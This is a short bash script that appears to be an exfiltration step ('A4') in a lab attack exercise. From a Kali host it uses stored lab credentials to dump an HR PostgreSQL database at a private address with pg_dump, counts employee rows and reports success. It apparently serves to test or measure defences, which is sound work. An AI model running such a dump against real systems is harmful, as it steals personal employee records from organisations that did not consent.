#!/usr/bin/env bash
# A4 exfiltration. From Kali, dump the cloud database with pg_dump. Prints "<ok|fail> <rows> <bytes>".
set -eu; . /tmp/.lab
if pg_dump -h 10.20.2.10 -U hr -d hr --no-owner > /tmp/d.sql 2>/tmp/e; then ok=ok; else ok=fail; fi
rows=$(psql -h 10.20.2.10 -U hr -d hr -tAc 'select count(*) from employees' 2>/dev/null | tr -d '[:space:]')
echo "$ok ${rows:-0} $(wc -c < /tmp/d.sql)"
